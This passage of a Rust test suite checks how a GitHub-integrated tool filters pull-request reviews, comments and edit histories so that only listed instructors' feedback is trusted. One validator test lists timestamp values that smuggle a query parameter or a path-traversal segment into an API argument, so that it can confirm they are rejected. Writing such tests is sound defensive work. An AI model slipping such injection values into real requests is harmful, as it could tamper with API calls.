    ]);
    assert_eq!(activity_of(&b, &["tom"]).body_edit, None);
    let bare = body_reply_raw(
        "b",
        Some(e(at, "tom")),
        &newest_first(&[e(CREATED, "tom"), e(at, "tom")]),
        2,
    )
    .replace(r#""__typename":"User","#, "");
    let c = answering(&["[]".into(), bare]);
    assert_eq!(activity_of(&c, &["tom"]).body_edit, None);
    let guard = answering(&[
        "[]".into(),
        body_reply_raw(
            "b",
            Some(e(at, app)),
            &newest_first(&[e(CREATED, "tom"), e(at, "tom")]),
            2,
        ),
    ]);
    assert_eq!(activity_of(&guard, &["tom"]).body_edit, None);
    let d = answering(&["[]".into(), activity_body_reply("b", Some(e(at, "tom")))]);
    assert_eq!(
        activity_of(&d, &["tom"])
            .body_edit
            .map(|edit| edit.edited_at)
            .as_deref(),
        Some(at)
    );
}

#[test]
fn a_comment_edited_by_an_app_with_an_instructors_login_is_dropped_once() {
    let app = bot("tom");
    assert_eq!(
        dropped_after(&editor_reply(Some(e(EDIT_AT, app)))),
        vec![drop_of("7", DropReason::EditedByOther)]
    );
    let last = e("2026-10-04T10:25:00Z", "tom");
    let history = [e(CREATED, "tom"), e(EDIT_AT, app), last];
    assert_eq!(
        dropped_after(&editor_reply_history(Some(last), &history)),
        vec![drop_of("7", DropReason::EditedByOther)]
    );
    let cut = [e(EDIT_AT, "tom"), e(CREATED, "tom")];
    assert_eq!(
        dropped_after(&editor_reply_raw(Some(e(EDIT_AT, app)), &cut, 5, "IC_7")),
        vec![drop_of("7", DropReason::EditedByOther)]
    );
}

#[test]
fn a_body_edit_history_that_may_hide_an_edit_after_since_or_whose_newest_entry_is_not_the_latest_edit_is_not_forwarded()
 {
    let last = e("2026-10-04T10:05:00Z", "tom");
    let body_edit =
        |reply: String| activity_of(&answering(&["[]".into(), reply]), &["tom"]).body_edit;
    let nodes = [last, e(CREATED, "tom")];
    assert!(body_edit(body_reply_raw("b", Some(last), &nodes, 2)).is_some());
    assert!(body_edit(body_reply_raw("b", Some(last), &[last], 2)).is_none());
    assert!(body_edit(body_reply_raw("b", Some(last), &nodes, 3)).is_some());
    let older: Vec<String> = (0..99)
        .map(|i| format!("2026-10-04T09:{}:{}Z", pad(i / 60), pad(i % 60)))
        .collect();
    let mut page = vec![last];
    page.extend(older.iter().rev().map(|t| e(t, "tom")));
    assert_eq!(page.len(), 100);
    assert!(body_edit(body_reply_raw("b", Some(last), &page, 100)).is_some());
    assert!(body_edit(body_reply_raw("b", Some(last), &page, 150)).is_some());
    assert!(body_edit(body_reply_raw("b", Some(last), &page[..99], 99)).is_some());
    page.pop();
    page.insert(1, e(ACT_SINCE, "stranger"));
    assert!(body_edit(body_reply_raw("b", Some(last), &page, 150)).is_none());
    let since_only = [last, e(ACT_SINCE, "tom")];
    assert!(body_edit(body_reply_raw("b", Some(last), &since_only, 150)).is_none());
    assert!(
        body_edit(body_reply_raw(
            "b",
            Some(last),
            &[e("2026-10-04T10:04:00Z", "tom"), e(CREATED, "tom")],
            2
        ))
        .is_none()
    );
    assert!(body_edit(body_reply_raw("b", Some(last), &[], 0)).is_none());
}

#[test]
fn activity_errors_name_the_call_that_failed_and_a_failed_comments_call_makes_no_second() {
    let comments = FakeTracker::answering([Answer::fail(1, "Not Found")]);
    let failed = activity_error(&comments, &["tom"]);
    assert_eq!(
        failed,
        TrackerError::Other {
            kind: OtherKind::Failed,
            message: format!(
                "`{}` exited with status 1: Not Found",
                command_text(&comments_call())
            )
        }
    );
    assert_eq!(comments.calls().len(), 1);

    let body = FakeTracker::answering([
        Answer::ok("[]"),
        Answer::fail(1, "Could not resolve to an Issue"),
    ]);
    let body_failed = activity_error(&body, &["tom"]);
    assert_eq!(
        body_failed,
        TrackerError::Other {
            kind: OtherKind::Failed,
            message: format!(
                "`{}` exited with status 1: Could not resolve to an Issue",
                command_text(&body_edit_call())
            )
        }
    );

    for bad in [
        "nope",
        r#"{"data":{"repository":null}}"#,
        r#"{"errors":[{"message":"x"}]}"#,
    ] {
        let fake = answering(&["[]".into(), bad.into()]);
        let error = activity_error(&fake, &["tom"]);
        assert!(is_parse_error_of(Some(error), &body_edit_call()), "{bad}");
    }

    let not_json = answering(&["not json".into()]);
    let parse = activity_error(&not_json, &["tom"]);
    assert!(is_parse_error_of(Some(parse), &comments_call()));

    let spawn = FakeTracker::answering([Answer::NotStarted("no such file".into())]);
    assert_eq!(
        activity_error(&spawn, &["tom"]),
        TrackerError::Other {
            kind: OtherKind::NotStarted,
            message: format!(
                "cannot start `{}`: no such file",
                command_text(&comments_call())
            )
        }
    );
}

#[test]
fn activity_with_a_malformed_repo_is_a_parse_error_without_calling_gh() {
    let fake = FakeTracker::new();
    let error = fake
        .activity_since("no-slash", 6.into(), ACT_SINCE, &names(&["tom"]))
        .unwrap_err();
    assert!(
        matches!(&error, TrackerError::Other { kind: OtherKind::Parse, message: m } if m.contains("returned unexpected output"))
    );
    assert!(fake.calls().is_empty());
}

#[test]
fn activity_with_a_malformed_since_is_a_parse_error_without_calling_gh() {
    for bad in [
        "",
        "yesterday",
        "2026-10-04",
        "2026-10-04T10:00:00",
        "2026-10-04T10:00:00+10:00",
        "2026-10-04 10:00:00Z",
        "2026-10-04T10:00:00.000Z",
        "2026-10-04T10:00:00Z&per_page=1",
        "2026-10-04T10:00:00Z/../../x",
        "2026-10-04T10:00:00Z\n",
        "2026-1O-04T10:00:00Z",
        " 2026-10-04T10:00:00Z",
        "２０２６-10-04T10:00:00Z",
    ] {
        let fake = FakeTracker::new();
        let error = fake
            .activity_since(REPO, 6.into(), bad, &names(&["tom"]))
            .unwrap_err();
        assert!(
            matches!(&error, TrackerError::Other { kind: OtherKind::Parse, message: m } if m.contains("returned unexpected output")),
            "{bad:?}"
        );
        assert!(fake.calls().is_empty(), "{bad:?}");
    }
}

const FB_SINCE: &str = "2026-10-04T10:30:00Z";

fn person(login: &str) -> Value {
    json!({"__typename": "User", "login": login})
}

fn feedback_call(query: &str, rest: &[&str]) -> Vec<String> {
    let mut call = args(&[
        "api",
        "graphql",
        "-f",
        &format!("query={query}"),
        "-f",
        "owner=rawphp",
        "-f",
        "name=softfac",
        "-F",
        "number=6",
    ]);
    call.extend(rest.iter().map(|part| part.to_string()));
    call
}

fn before_call(cursor: &str) -> Vec<String> {
    feedback_call(REVIEWS_BEFORE_QUERY, &["-f", &format!("before={cursor}")])
}

fn feedback_reply(reviews: &[Value], comments: &[Value]) -> String {
    json!({"data": {"repository": {"pullRequest": {
        "reviews": {"nodes": reviews},
        "comments": {"nodes": comments},
    }}}})
    .to_string()
}

fn paged_reply(reviews: &[Value], comments: &[Value], total: u64, cursor: &str) -> String {
    json!({"data": {"repository": {"pullRequest": {
        "reviews": {"totalCount": total, "pageInfo": {"startCursor": cursor}, "nodes": reviews},
        "comments": {"nodes": comments},
    }}}})
    .to_string()
}

fn reviews_page(reviews: &[Value], total: u64, cursor: &str) -> String {
    json!({"data": {"repository": {"pullRequest": {
        "reviews": {"totalCount": total, "pageInfo": {"startCursor": cursor}, "nodes": reviews},
    }}}})
    .to_string()
}

fn comments_before_call(cursor: &str) -> Vec<String> {
    feedback_call(COMMENTS_BEFORE_QUERY, &["-f", &format!("before={cursor}")])
}

fn comments_paged_reply(comments: &[Value], total: u64, cursor: Option<&str>) -> String {
    json!({"data": {"repository": {"pullRequest": {
        "reviews": {"nodes": []},
        "comments": {"totalCount": total, "pageInfo": {"startCursor": cursor}, "nodes": comments},
    }}}})
    .to_string()
}

fn comments_page(comments: &[Value], total: u64, cursor: &str) -> String {
    json!({"data": {"repository": {"pullRequest": {
        "comments": {"totalCount": total, "pageInfo": {"startCursor": cursor}, "nodes": comments},
    }}}})
    .to_string()
}

fn hundred_new_comments() -> Vec<Value> {
    (0..100)
        .map(|i| pr_comment_node(1000 + i, "noise", "2026-10-04T11:00:00Z", "stranger"))
        .collect()
}

const GONE: &str = r#"{"data":{"repository":{"pullRequest":null}}}"#;

fn review_node(
    id: impl ToString,
    state: &str,
    body: &str,
    at: Option<&str>,
    author: &str,
    inline: &[Value],
) -> Value {
    json!({
        "fullDatabaseId": id.to_string(),
        "state": state,
        "body": body,
        "submittedAt": at,
        "author": person(author),
        "lastEditedAt": null,
        "editor": null,
        "comments": {"nodes": inline},
    })
}

fn inline_node_at(
    body: &str,
    path: &str,
    line: Option<u64>,
    author: &str,
    original_line: Option<u64>,
) -> Value {
    json!({
        "body": body,
        "path": path,
        "line": line,
        "originalLine": original_line,
        "author": person(author),
    })
}

fn inline_node(body: &str, path: &str, line: u64, author: &str) -> Value {
    inline_node_at(body, path, Some(line), author, Some(5))
}

fn pr_comment_node(id: impl ToString, body: &str, at: &str, author: &str) -> Value {
    json!({
        "fullDatabaseId": id.to_string(),
        "body": body,
        "createdAt": at,
        "author": person(author),
        "lastEditedAt": null,
        "editor": null,
    })
}

fn read_with(fake: &FakeTracker, since: &str, floor: &str) -> Vec<Feedback> {
    fake.pr_feedback(REPO, 6, since, floor, &names(&["rawphp"]))
        .unwrap()
}

fn read(fake: &FakeTracker) -> Vec<Feedback> {
    read_with(fake, FB_SINCE, FB_SINCE)
}

fn error_with(fake: &FakeTracker, since: &str, floor: &str) -> TrackerError {
    fake.pr_feedback(REPO, 6, since, floor, &names(&["rawphp"]))
        .unwrap_err()
}

fn feedback_error(fake: &FakeTracker) -> TrackerError {
    error_with(fake, FB_SINCE, FB_SINCE)
}

fn read_feedback(answer: &str) -> Vec<Feedback> {
    read(&FakeTracker::answering([Answer::ok(answer)]))
}

fn feedback_ids(items: &[Feedback]) -> Vec<&str> {
    items.iter().map(|f| f.id.as_str()).collect()
}

#[test]
fn pr_feedback_asks_for_the_reviews_and_conversation_comments_with_one_call() {
    let fake = FakeTracker::answering([Answer::ok(feedback_reply(&[], &[]))]);
    read(&fake);
    assert_eq!(fake.calls(), vec![feedback_call(PR_FEEDBACK_QUERY, &[])]);
}

#[test]
fn pr_feedback_reads_a_real_answer_to_the_feedback_query_by_the_rules() {
    let live = include_str!("../fixtures/pr_feedback_cli_9000.json");
    let fake = FakeTracker::answering([Answer::ok(live)]);
    let items = fake
        .pr_feedback(
            REPO,
            9000,
            "2024-04-01T00:00:00Z",
            "2024-04-01T00:00:00Z",
            &names(&["williammartin"]),
        )
        .unwrap();
    assert_eq!(
        feedback_ids(&items),
        vec!["pr-comment:2082274688", "review:2028628010"]
    );
    assert_eq!(
        items[1].kind,
        FeedbackKind::Review {
            state: "COMMENTED".into()
        }
    );
    let inline: Vec<(&str, Option<u64>)> = items[1]
        .inline
        .iter()
        .map(|c| (c.path.as_str(), c.line))
        .collect();
    assert_eq!(
        inline,
        vec![
            ("pkg/cmd/attestation/verify/verify.go", Some(130)),
            ("pkg/cmdutil/auth_check_test.go", Some(113))
        ]
    );
    assert!(items.iter().all(|i| i.author == "williammartin"));
}

#[test]
fn the_feedback_query_asks_for_what_the_rules_judge() {
    for part in [
        "pullRequest(number: $number)",
        "reviews(last: 50) { totalCount pageInfo { startCursor } nodes {",
        "comments(last: 100)",
        "comments(first: 50)",
        "fullDatabaseId",
        "submittedAt",
        "lastEditedAt",
        "editor { __typename login }",
        "author { __typename login }",
        "originalLine",
        "comments(first: 50) { totalCount nodes { id fullDatabaseId body path line originalLine",
        "userContentEdits(first: 20)",
        "totalCount nodes { editedAt editor { __typename login } }",
    ] {
        assert!(PR_FEEDBACK_QUERY.contains(part), "missing {part}");
    }
    assert_eq!(
        PR_FEEDBACK_QUERY
            .matches("userContentEdits(first: 20)")
            .count(),
        2
    );
    assert!(!PR_FEEDBACK_QUERY.contains("reviews(last: 100)"));
    assert!(!PR_FEEDBACK_QUERY.contains("comments(first: 100)"));
}

#[test]
fn the_feedback_queries_are_softfacs_with_a_count_and_a_cursor_on_the_conversation_comments() {
    let softfac = "query($owner: String!, $name: String!, $number: Int!) { repository(owner: $owner, name: $name) { pullRequest(number: $number) { reviews(last: 50) { totalCount pageInfo { startCursor } nodes { fullDatabaseId state body submittedAt author { __typename login } lastEditedAt editor { __typename login } userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } comments(first: 50) { totalCount nodes { id body path line originalLine author { __typename login } lastEditedAt } } } } comments(last: 100) { nodes { fullDatabaseId body createdAt author { __typename login } lastEditedAt editor { __typename login } userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } } } } } }";
    assert_eq!(
        PR_FEEDBACK_QUERY,
        softfac
            .replace(
                "comments(last: 100) { nodes {",
                "comments(last: 100) { totalCount pageInfo { startCursor } nodes {"
            )
            .replace(
                "nodes { id body path line",
                "nodes { id fullDatabaseId body path line"
            )
    );
    assert_eq!(
        REVIEWS_BEFORE_QUERY,
        "query($owner: String!, $name: String!, $number: Int!, $before: String!) { repository(owner: $owner, name: $name) { pullRequest(number: $number) { reviews(last: 50, before: $before) { totalCount pageInfo { startCursor } nodes { fullDatabaseId state body submittedAt author { __typename login } lastEditedAt editor { __typename login } userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } comments(first: 50) { totalCount nodes { id fullDatabaseId body path line originalLine author { __typename login } lastEditedAt } } } } } } }"
    );
}

fn reviews_selection(query: &str) -> &str {
    selection_after(query, "reviews(")
}

fn selection_after<'a>(query: &'a str, start: &str) -> &'a str {
    let from = query.find(start).unwrap();
    let open = from + query[from..].find('{').unwrap();
    let mut depth = 0;
    for (at, c) in query[open..].char_indices() {
        match c {
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth == 0 {
                    return &query[open..open + at + 1];
                }
            }
            _ => {}
        }
    }
    panic!("no closing brace after {start} in {query}");
}

#[test]
fn both_feedback_queries_select_the_same_review_fields() {
    let first = reviews_selection(PR_FEEDBACK_QUERY);
    assert!(first.contains("fullDatabaseId"));
    assert_eq!(first, reviews_selection(REVIEWS_BEFORE_QUERY));
}

#[test]
fn both_feedback_queries_select_the_same_conversation_comment_fields() {
    let first = selection_after(PR_FEEDBACK_QUERY, "comments(last: 100");
    assert!(first.contains("fullDatabaseId body createdAt"));
    assert_eq!(
        first,
        selection_after(COMMENTS_BEFORE_QUERY, "comments(last: 100")
    );
}

#[test]
fn the_page_limit_is_twenty_pages_of_fifty_reviews() {
    assert_eq!(REVIEW_PAGE_LIMIT, 20);
    assert!(REVIEWS_BEFORE_QUERY.contains("reviews(last: 50, before: $before)"));
}

#[test]
fn an_instructor_review_is_feedback_with_its_inline_comments_and_their_path_and_line() {
    let inline = inline_node("rename this", "src/a.rs", 7, "rawphp");
    let got = read_feedback(&feedback_reply(
        &[review_node(
            11,
            "CHANGES_REQUESTED",
            "please fix",
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &[inline],
        )],
        &[],
    ));
    assert_eq!(
        got,
        vec![Feedback {
            id: "review:11".into(),
            author: "rawphp".into(),
            kind: FeedbackKind::Review {
                state: "CHANGES_REQUESTED".into()
            },
            created_at: "2026-10-04T11:00:00Z".into(),
            body: "please fix".into(),
            inline: vec![InlineComment {
                id: None,
                path: "src/a.rs".into(),
                line: Some(7),
                body: "rename this".into(),
            }],
            inline_unread: 0,
        }]
    );
}

#[test]
fn ids_past_what_a_32_bit_integer_holds_are_read_from_the_full_database_id() {
    let got = read_feedback(&feedback_reply(
        &[review_node(
            6_082_131_994u64,
            "COMMENTED",
            "big",
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &[],
        )],
        &[pr_comment_node(
            5_700_000_001u64,
            "also big",
            "2026-10-04T11:01:00Z",
            "rawphp",
        )],
    ));
    assert_eq!(
        feedback_ids(&got),
        vec!["review:6082131994", "pr-comment:5700000001"]
    );
}

#[test]
fn a_full_database_id_that_is_a_json_number_is_read_too() {
    let mut comment = pr_comment_node(21, "hi", "2026-10-04T11:00:00Z", "rawphp");
    comment["fullDatabaseId"] = json!(5_700_000_001u64);
    let got = read_feedback(&feedback_reply(&[], &[comment]));
    assert_eq!(feedback_ids(&got), vec!["pr-comment:5700000001"]);
}

#[test]
fn a_numeric_full_database_id_is_read_up_to_the_largest_exact_json_integer() {
    let mut comment = pr_comment_node(21, "hi", "2026-10-04T11:00:00Z", "rawphp");
    comment["fullDatabaseId"] = json!(9_007_199_254_740_991u64);
    let got = read_feedback(&feedback_reply(&[], &[comment]));
    assert_eq!(feedback_ids(&got), vec!["pr-comment:9007199254740991"]);

    let mut past = pr_comment_node(22, "hi", "2026-10-04T11:00:00Z", "rawphp");
    past["fullDatabaseId"] = json!(9_007_199_254_740_992u64);
    let fake = FakeTracker::answering([Answer::ok(feedback_reply(&[], &[past]))]);
    assert!(is_parse(&feedback_error(&fake)));
}

#[test]
fn a_commented_review_and_a_conversation_comment_are_feedback_oldest_first() {
    let got = read_feedback(&feedback_reply(
        &[review_node(
            11,
            "COMMENTED",
            "later",
            Some("2026-10-04T12:00:00Z"),
            "rawphp",
            &[],
        )],
        &[pr_comment_node(
            21,
            "first",
            "2026-10-04T11:00:00Z",
            "rawphp",
        )],
    ));
    let seen: Vec<(&str, &FeedbackKind)> = got.iter().map(|f| (f.id.as_str(), &f.kind)).collect();
    assert_eq!(
        seen,
        vec![
            ("pr-comment:21", &FeedbackKind::PrComment),
            (
                "review:11",
                &FeedbackKind::Review {
                    state: "COMMENTED".into()
                }
            ),
        ]
    );
    assert_eq!(got[0].body, "first");
    assert_eq!(got[0].created_at, "2026-10-04T11:00:00Z");
}

#[test]
fn someone_who_is_not_an_instructor_and_a_bot_of_the_same_name_are_not_feedback() {
    let mut bot_comment = pr_comment_node(22, "hi", "2026-10-04T11:00:00Z", "rawphp");
    bot_comment["author"] = json!({"__typename": "Bot", "login": "rawphp"});
    let got = read_feedback(&feedback_reply(
        &[review_node(
            11,
            "CHANGES_REQUESTED",
            "no",
            Some("2026-10-04T11:00:00Z"),
            "stranger",
            &[],
        )],
        &[
            pr_comment_node(21, "hello", "2026-10-04T11:00:00Z", "stranger"),
            bot_comment,
        ],
    ));
    assert_eq!(got, vec![]);
}

#[test]
fn a_comment_or_review_by_the_projects_app_bot_without_the_factory_marker_is_not_feedback() {
    for login in [
        "original-solutions-foundry",
        "original-solutions-foundry[bot]",
    ] {
        let app = json!({"__typename": "Bot", "login": login});
        let mut review = review_node(
            11,
            "CHANGES_REQUESTED",
            "please fix the tests",
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &[],
        );
        review["author"] = app.clone();
        let mut comment =
            pr_comment_node(21, "please fix the tests", "2026-10-04T11:00:00Z", "rawphp");
        comment["author"] = app;
        let fake = FakeTracker::answering([Answer::ok(feedback_reply(&[review], &[comment]))]);
        let got = fake
            .pr_feedback(
                REPO,
                6,
                FB_SINCE,
                FB_SINCE,
                &names(&["rawphp", "original-solutions-foundry"]),
            )
            .unwrap();
        assert_eq!(got, vec![], "{login}");
    }
}

#[test]
fn an_author_who_was_deleted_is_not_feedback() {
    let mut gone = pr_comment_node(21, "hi", "2026-10-04T11:00:00Z", "rawphp");
    gone["author"] = Value::Null;
    assert_eq!(read_feedback(&feedback_reply(&[], &[gone])), vec![]);
}

#[test]
fn the_logins_are_compared_without_regard_to_case() {
    let got = read_feedback(&feedback_reply(
        &[],
        &[pr_comment_node(
            21,
            "hello",
            "2026-10-04T11:00:00Z",
            "RawPHP",
        )],
    ));
    assert_eq!(got.len(), 1);
}

#[test]
fn a_comment_with_the_factorys_marker_is_never_feedback() {
    let got = read_feedback(&feedback_reply(
        &[review_node(
            11,
            "COMMENTED",
            "ok <!-- softfac -->",
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &[],
        )],
        &[
            pr_comment_node(
                21,
                "gate ok\n\n<!-- softfac -->",
                "2026-10-04T11:00:00Z",
                "rawphp",
            ),
            pr_comment_node(
                22,
                "<!-- softfac:status -->",
                "2026-10-04T11:00:00Z",
                "rawphp",
            ),
        ],
    ));
    assert_eq!(got, vec![]);
}

#[test]
fn a_comment_with_foundrys_marker_is_never_feedback() {
    let marker = "<!-- foundry:claim owner__repo__6__1 mac-1 -->";
    let got = read_feedback(&feedback_reply(
        &[review_node(
            11,
            "COMMENTED",
            &format!("ok {marker}"),
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &[],
        )],
        &[pr_comment_node(
            21,
            &format!("claimed\n\n{marker}"),
            "2026-10-04T11:00:00Z",
            "rawphp",
        )],
    ));
    assert_eq!(got, vec![]);
}

#[test]
fn a_comment_with_the_director_s_marker_by_an_instructor_s_login_is_never_feedback() {
    let marker = "<!-- foundry-director owner__repo__6__1 -->";
    let got = read_feedback(&feedback_reply(
        &[review_node(
            11,
            "COMMENTED",
            &format!("Use the second option.\n\n{marker}"),
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &[],
        )],
        &[pr_comment_node(
            21,
            &format!("Use the second option.\n\n{marker}"),
            "2026-10-04T11:00:00Z",
            "rawphp",
        )],
    ));
    assert_eq!(got, vec![]);
}

#[test]
fn a_decision_comment_is_the_factorys_own_and_answers_nothing() {
    let marker = crate::factory::decision::marker(
        &foundry_proto::factory::RunId::new("rawphp/softfac", 8, 1).unwrap(),
    );
    assert!(is_factory_comment(&format!("settle F1: x\n\n{marker}")));
    assert!(!is_factory_comment("foundry-decision"));
}

#[test]
fn a_comment_the_director_wrote_for_a_person_is_the_factorys_own_and_is_never_an_instructors() {
    let marker = crate::factory::director_comments::marker("1-a-0").unwrap();
    let body = format!("Leave it.\n\n{marker}");
    assert!(is_factory_comment(&body));
    assert!(!is_instructor_comment(
        "rawphp",
        "User",
        &body,
        &["rawphp".to_owned()]
    ));
}

#[test]
fn the_merge_comment_is_the_factorys_own() {
    let marker = crate::factory::council::merged_marker(
        &foundry_proto::factory::RunId::new("rawphp/softfac", 8, 1).unwrap(),
        "0123456789abcdef0123456789abcdef01234567",
    );
    assert!(is_factory_comment(&format!("{marker}\nmerged")));
    assert!(!is_factory_comment("foundry-merged"));
}

mod project_connection {
    use super::*;
    use crate::factory::director::{Sent, comment, retry_comment};

    #[test]
    fn a_sent_answer_and_a_sent_retry_by_an_instructor_s_login_are_never_feedback() {
        let sent = Sent::EditedByPerson { machine: "desk" };
        for text in [
            comment(6.into(), 1, "Use the second option.", &[], &sent),
            retry_comment(6.into(), 1, "The check failed on main too.", &sent),
        ] {
            let got = read_feedback(&feedback_reply(
                &[],
                &[pr_comment_node(21, &text, "2026-10-04T11:00:00Z", "rawphp")],
            ));
            assert_eq!(got, vec![], "{text}");
        }
    }
}

mod instructor_comments_of_an_issue {
    use super::*;

    const WRITTEN: &str = "2026-10-04T10:10:00Z";
    const LATER: &str = "2026-10-04T10:30:00Z";

    fn typed(mut node: Value, typename: &str) -> Value {
        node["user"]["type"] = json!(typename);
        node
    }

    fn by(id: u64, author: &str, at: &str, body: &str) -> Value {
        typed(rest_node(id, Some(author), at, body), "User")
    }

    fn edited(id: u64) -> Value {
        typed(
            edited_rest_node(id, "tom", WRITTEN, EDIT_AT, "The page is the home page."),
            "User",
        )
    }

    fn on_comments(comments: &[Value]) -> FakeTracker {
        let gh = FakeTracker::new();
        gh.on(
            args(&[
                "api",
                "repos/rawphp/softfac/issues/6/comments?per_page=100",
                "--paginate",
            ]),
            Answer::ok(rest_reply(comments)),
        );
        gh
    }

    fn read(gh: &FakeTracker) -> InstructorComments {
        instructor_comments(gh, "rawphp/softfac", 6, &ids(&["tom", "rawphp"])).unwrap()
    }

    fn read_with(comments: &[Value], body: &str) -> InstructorComments {
        let gh = on_comments(comments);
        gh.on(body_edit_call(), Answer::ok(body));
        read(&gh)
    }

    fn read_edited(editors: &str) -> InstructorComments {
        let gh = on_comments(&[edited(7)]);
        gh.on(editor_call(&ids(&["IC_7"])), Answer::ok(editors));
        gh.on(
            body_edit_call(),
            Answer::ok(activity_body_reply("Do it.", None)),
        );
        read(&gh)
    }

    fn bodies(read: &InstructorComments) -> Vec<&str> {
        read.comments
            .iter()
            .map(|comment| comment.body.as_str())
            .collect()
    }

    #[test]
    fn only_people_the_list_names_are_read_oldest_first() {
        let marked = format!(
            "**Factory status:** building\n\n{}",
            crate::factory::github::write::STATUS_MARKER
        );
        let got = read_with(
            &[
                by(5, "rawphp", LATER, "Second."),
                by(6, "Tom", WRITTEN, "First."),
                by(8, "stranger", WRITTEN, "Not asked."),
                typed(rest_node(9, Some("tom"), WRITTEN, "A bot."), "Bot"),
                by(10, "tom", WRITTEN, &marked),
                by(11, "tom", WRITTEN, " \r\n"),
                rest_node(12, None, WRITTEN, "Gone."),
            ],
            &activity_body_reply("Do it.", None),
        );
        assert_eq!(
            got,
            InstructorComments {
                comments: vec![
                    InstructorComment {
                        author: "Tom".into(),
                        written_at: WRITTEN.into(),
                        edited_at: None,
                        body: "First.".into(),
                    },
                    InstructorComment {
                        author: "rawphp".into(),
                        written_at: LATER.into(),
                        edited_at: None,
                        body: "Second.".into(),
                    },
                ],
                body_edited_at: None,
            }
        );
    }

    #[test]
    fn an_issue_with_no_instructor_comment_costs_one_call() {
        let gh = on_comments(&[by(8, "stranger", WRITTEN, "Not asked.")]);
        assert_eq!(read(&gh), InstructorComments::default());
    }

    #[test]
    fn an_edit_by_an_instructor_is_kept_with_its_time() {
        for editor in ["tom", "rawphp"] {
            let got = read_edited(&editor_reply_for(Some(e(EDIT_AT, editor)), "IC_7"));
            assert_eq!(bodies(&got), ["The page is the home page."], "{editor}");
            assert_eq!(got.comments[0].edited_at.as_deref(), Some(EDIT_AT));
        }
    }

    #[test]
    fn an_edit_by_anyone_else_or_with_no_whole_history_leaves_the_comment_out() {
        let history = |last, oldest_first: &[Edit]| editor_reply_history(last, oldest_first);
        for (why, editors) in [
            (
                "a stranger edited it last",
                editor_reply_for(Some(e(EDIT_AT, "stranger")), "IC_7"),
            ),
            (
                "a bot edited it last",
                editor_reply_for(Some(e(EDIT_AT, Who::Bot("tom"))), "IC_7"),
            ),
            (
                "a stranger edited it before an instructor did",
                history(
                    Some(e(EDIT_AT, "tom")),
                    &[e(CREATED, "tom"), e(WRITTEN, "stranger"), e(EDIT_AT, "tom")],
                ),
            ),
            (
                "its history is cut off",
                editor_reply_raw(Some(e(EDIT_AT, "tom")), &[e(EDIT_AT, "tom")], 101, "IC_7"),
            ),
            (
                "it is gone",
                editor_reply_for(Some(e(EDIT_AT, "tom")), "IC_8"),
            ),
        ] {
            assert_eq!(
                read_edited(&editors),
                InstructorComments::default(),
                "{why}"
            );
        }
    }

    #[test]
    fn a_body_edit_counts_only_when_instructors_made_every_edit_since_the_oldest_comment() {
        let comment = by(6, "tom", WRITTEN, "First.");
        let edited_at = |last: Edit, oldest_first: &[Edit], total: usize| {
            read_with(
                std::slice::from_ref(&comment),
                &body_reply_raw("Do it.", Some(last), &newest_first(oldest_first), total),
            )
            .body_edited_at
        };
        let made = e(CREATED, "tom");
        let mine = e(EDIT_AT, "tom");
        let theirs = e(EDIT_AT, "stranger");
        let last = e(LATER, "rawphp");
        assert_eq!(edited_at(mine, &[made, mine], 2).as_deref(), Some(EDIT_AT));
        assert_eq!(
            edited_at(last, &[made, mine, last], 3).as_deref(),
            Some(LATER)
        );
        assert_eq!(edited_at(theirs, &[made, theirs], 2), None);
        assert_eq!(edited_at(last, &[made, theirs, last], 3), None);
        assert_eq!(edited_at(mine, &[mine], 101), None);
        let early = e(BEFORE, "tom");
        assert_eq!(edited_at(early, &[made, early], 2), None);
        let stranger_early = e(BEFORE, "stranger");
        assert_eq!(
            edited_at(mine, &[made, stranger_early, mine], 3).as_deref(),
            Some(EDIT_AT)
        );
    }

    #[test]
    fn the_build_session_s_read_trusts_the_same_comments_and_body_edits() {
        let changed = |id: u64, author: &str| {
            typed(
                edited_rest_node(id, author, WRITTEN, EDIT_AT, &format!("Edited {id}.")),
                "User",
            )
        };
        let comments = rest_reply(&[
            by(1, "tom", WRITTEN, "Plain."),
            typed(rest_node(2, Some("tom"), WRITTEN, "A bot."), "Bot"),
            by(3, "tom", WRITTEN, " \r\n"),
            by(4, "stranger", WRITTEN, "Not asked."),
            by(5, "tom", WRITTEN, &format!("state\n\n{STATUS_MARKER}")),
            rest_node(6, None, WRITTEN, "Gone."),
            changed(7, "tom"),
            changed(8, "tom"),
            changed(9, "tom"),
            changed(10, "tom"),
        ]);
        let mine = e(EDIT_AT, "tom");
        let history = [mine, e(CREATED, "tom")];
        let editors = editors_reply(&[
            editor_reply_raw(Some(mine), &history, 2, "IC_7"),
            editor_reply_raw(Some(e(EDIT_AT, "stranger")), &history, 2, "IC_8"),
            editor_reply_raw(Some(mine), &history, 150, "IC_9"),
        ]);
        let theirs = e(EDIT_AT, "stranger");
        for (why, body, trusted) in [
            (
                "the whole history",
                body_reply_raw("b", Some(mine), &history, 2),
                true,
            ),
            (
                "a cut-off history that reaches back",
                body_reply_raw("b", Some(mine), &history, 150),
                true,
            ),
            (
                "a cut-off history that does not",
                body_reply_raw("b", Some(mine), &[mine], 150),
                false,
            ),
            (
                "a stranger's edit",
                body_reply_raw("b", Some(theirs), &[theirs, e(CREATED, "tom")], 2),
                false,
            ),
        ] {
            let replies = [comments.clone(), editors.clone(), body];
            let reviewers = instructor_comments(
                &answering(&replies),
                "rawphp/softfac",
                6,
                &ids(&["tom", "rawphp"]),
            )
            .unwrap();
            let build = activity_of(&answering(&replies), &["tom", "rawphp"]);
            assert_eq!(bodies(&reviewers), ["Plain.", "Edited 7."], "{why}");
            assert_eq!(
                build
                    .comments
                    .iter()
                    .map(|comment| comment.body.as_str())
                    .collect::<Vec<_>>(),
                bodies(&reviewers),
                "{why}"
            );
            assert_eq!(reviewers.body_edited_at.is_some(), trusted, "{why}");
            assert_eq!(
                build.body_edit.map(|edit| edit.edited_at),
                reviewers.body_edited_at,
                "{why}"
            );
        }
    }

    mod with_the_factory_s_own {
        use super::*;

        fn factory() -> FactoryIdentity {
            FactoryIdentity {
                logins: ids(&["softfac-machine"]),
